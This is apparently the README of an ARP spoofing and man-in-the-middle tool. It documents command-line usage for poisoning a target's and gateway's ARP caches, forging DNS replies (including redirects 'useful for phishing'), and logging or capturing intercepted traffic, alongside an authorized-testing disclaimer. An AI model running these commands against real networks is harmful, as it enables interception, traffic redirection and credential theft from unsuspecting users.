# 🕸️ Advanced ARP Spoofer & MITM Framework

A professional-grade ARP spoofing tool with DNS spoofing, packet forwarding, target discovery, and traffic logging for authorized security testing.

## Features

- **ARP Cache Poisoning**: Bidirectional MITM between target and gateway
- **Auto Gateway Detection**: Automatically finds the default gateway
- **Network Discovery**: ARP/ICMP scanning to find live hosts
- **DNS Spoofing**: Redirect specified domains to custom IP addresses
- **IP Forwarding**: Automatic packet relay for transparent MITM
- **Traffic Monitoring**: Real-time protocol analysis of intercepted traffic
- **PCAP Recording**: Save all intercepted traffic for offline analysis
- **ARP Restoration**: Automatic cleanup on exit to restore network state
- **Colored Display**: Protocol-colored terminal output

## Architecture

```
                   ARP Spoofing (MITM)
                   ═══════════════════

  ┌────────┐         ┌───────────────┐         ┌─────────┐
  │ Target │◄──ARP──►│    Attacker   │◄──ARP──►│ Gateway │
  │  Host  │  poison │  (This Tool)  │  poison │ (Router)│
  └────┬───┘         └───────┬───────┘         └────┬────┘
       │                     │                       │
       │    Traffic flows    │    Traffic flows      │
       │    through attacker │    through attacker   │
       ▼                     ▼                       ▼
  ┌─────────────────────────────────────────────────────┐
  │              IP Forwarding Layer                      │
  │         (net.ipv4.ip_forward = 1)                    │
  └─────────────────────────────────────────────────────┘
       │                     │                       │
       ▼                     ▼                       ▼
  ┌────────────┐  ┌──────────────────┐  ┌────────────────┐
  │ Traffic    │  │ DNS Spoofer      │  │ Packet         │
  │ Logger     │  │ (Forge responses)│  │ Capture (PCAP) │
  └────────────┘  └──────────────────┘  └────────────────┘
```

### Attack Flow

```
1. Target sends ARP "Who has gateway?" 
   Attacker replies: "Gateway is at <attacker MAC>"

2. Gateway sends ARP "Who has target?"
   Attacker replies: "Target is at <attacker MAC>"

3. Now all traffic between target ↔ gateway passes through attacker

4. Attacker forwards packets (IP forwarding) → transparent MITM

5. Optional: DNS spoofing intercepts DNS queries and sends forged replies

6. On exit: Attacker sends correct ARP replies to restore tables
```

## Installation

```bash
# Install dependencies
pip install scapy colorama

# Optional: for network scanning features
pip install requests

# Linux: ensure IP forwarding is available
sudo sysctl net.ipv4.ip_forward   # Should show 1 or 0
```

## Usage

### Basic MITM Attack

```bash
# Auto-detect gateway, spoof target
sudo python3 arp_spoofer.py -t 192.168.1.100

# Specify gateway manually
sudo python3 arp_spoofer.py -t 192.168.1.100 -g 192.168.1.1

# Use specific interface
sudo python3 arp_spoofer.py -t 192.168.1.100 -i eth0
```

### Network Discovery

```bash
# Scan network first, then attack
sudo python3 arp_spoofer.py -t 192.168.1.100 --discover

# Custom scan range
sudo python3 arp_spoofer.py -t 192.168.1.100 --discover --discover-range 10.0.0.0/24
```

### DNS Spoofing

```bash
# Redirect specific domain
sudo python3 arp_spoofer.py -t 192.168.1.100 \
    --dns-spoof example.com=10.0.0.1

# Multiple domains with custom IPs
sudo python3 arp_spoofer.py -t 192.168.1.100 \
    --dns-spoof "example.com=10.0.0.1" "test.com=10.0.0.1"

# Wildcard DNS spoofing (all subdomains)
sudo python3 arp_spoofer.py -t 192.168.1.100 \
    --dns-spoof "*.example.com=10.0.0.1"

# Redirect to attacker's IP (default if no IP specified)
sudo python3 arp_spoofer.py -t 192.168.1.100 \
    --dns-spoof example.com
```

### Traffic Monitoring

```bash
# Monitor target's traffic
sudo python3 arp_spoofer.py -t 192.168.1.100 --monitor

# Monitor + save PCAP
sudo python3 arp_spoofer.py -t 192.168.1.100 --monitor -w mitm_capture.pcap

# Full attack with logging
sudo python3 arp_spoofer.py -t 192.168.1.100 \
    --monitor \
    --log-traffic \
    -w capture.pcap \
    --traffic-log traffic.log
```

### Advanced Options

```bash
# Custom spoof interval (5 seconds)
sudo python3 arp_spoofer.py -t 192.168.1.100 --interval 5

# Disable IP forwarding (passive monitoring only)
sudo python3 arp_spoofer.py -t 192.168.1.100 --no-forward

# Debug mode with log file
sudo python3 arp_spoofer.py -t 192.168.1.100 --debug --log-file attack.log
```

## Command Reference

| Flag | Description |
|------|-------------|
| `-t, --target` | **(Required)** Target IP address |
| `-g, --gateway` | Gateway IP (auto-detected if omitted) |
| `-i, --interface` | Network interface |
| `--interval` | Seconds between ARP spoof packets (default: 2.0) |
| `--no-forward` | Disable IP forwarding |
| `--dns-spoof` | DNS spoof rules: `domain[=IP]` |
| `--discover` | Scan network before attacking |
| `--discover-range` | CIDR range to scan |
| `--monitor` | Enable traffic monitoring |
| `-w, --pcap` | Save traffic to PCAP |
| `--log-traffic` | Log traffic to file |
| `--debug` | Debug logging |

## Output Example

```
  ╔═══════════════════════════════════════════════════════╗
  ║          Advanced ARP Spoofer v2.1.0                  ║
  ║              MITM Attack Framework                    ║
  ║                                                       ║
  ║  ⚠  FOR AUTHORIZED SECURITY TESTING ONLY  ⚠           ║
  ╚═══════════════════════════════════════════════════════╝

  [*] Attacker:  192.168.1.50 (aa:bb:cc:dd:ee:ff)
  [*] Interface: eth0
  [*] Gateway:   192.168.1.1 (00:11:22:33:44:55)
  [*] Target:    192.168.1.100 (66:77:88:99:aa:bb)

  Attack Configuration:
    Target:    192.168.1.100 (66:77:88:99:aa:bb)
    Gateway:   192.168.1.1 (00:11:22:33:44:55)
    Forward:   yes
    DNS Spoof: yes
    Interval:  2.0s

  14:23:01 [ARP] Sent spoof packets (total: 2)
  14:23:03 [ARP] Sent spoof packets (total: 4)
  [DNS-SPOOF] DNS spoofed: example.com → 10.0.0.1 (requested by 192.168.1.100)
  14:23:05 [ARP] Sent spoof packets (total: 6)

  ═══════════════════════════════════════════════════════
    Session Statistics
  ═══════════════════════════════════════════════════════
    ARP packets sent:  6
    DNS spoofed:       1
    Traffic breakdown:
      HTTP     : 42
      HTTPS    : 18
      DNS      : 5
  ═══════════════════════════════════════════════════════
```

## DNS Spoofing Details

The DNS spoofer intercepts DNS queries from the target and sends forged responses before the real DNS server can reply.

### Rule Format

```
domain=IP         Exact match: redirect domain to IP
*.domain=IP       Wildcard: redirect domain and all subdomains
domain            Redirect to attacker's own IP (useful for phishing)
```

### How It Works

```
Normal Flow:
  Target → DNS Query: "example.com?" → DNS Server
  Target ← DNS Response: "93.184.216.34" ← DNS Server

With DNS Spoofing:
  Target → DNS Query: "example.com?" ──┐
                                       │ Intercepted by attacker
  Target ← DNS Response: "10.0.0.1" ←─┘ (forged response sent first)
  Target ← DNS Response: "93.184.216.34" ← DNS Server (arrives late, ignored)
```

## Network Discovery

When using `--discover`, the tool performs an ARP scan of the local network:

```
  IP Address           MAC Address            Hostname
  ────────────────────────────────────────────────────
  192.168.1.1          00:11:22:33:44:55      router.local
  192.168.1.100        66:77:88:99:aa:bb      desktop-pc
  192.168.1.105        cc:dd:ee:ff:00:11      phone.local

  Found 3 host(s).
```

## ARP Restoration

On exit (Ctrl+C), the tool automatically:

1. Sends 5 rounds of correct ARP replies to both target and gateway
2. Restores the original ARP table entries
3. Disables IP forwarding (if it was enabled)
4. Saves any captured PCAP data
5. Displays session statistics

## Security Notes

⚠️ **This tool is for authorized security testing and educational purposes only.**

- Only use on networks you own or have explicit written permission to test
- ARP spoofing disrupts network traffic and may cause service interruptions
- Always use the automatic ARP restoration (don't kill -9)
- DNS spoofing can break HTTPS certificate validation for targets
- Monitor network stability during testing
- Document all authorized testing activities
- Follow responsible disclosure practices

## License

MIT License - For authorized testing only.
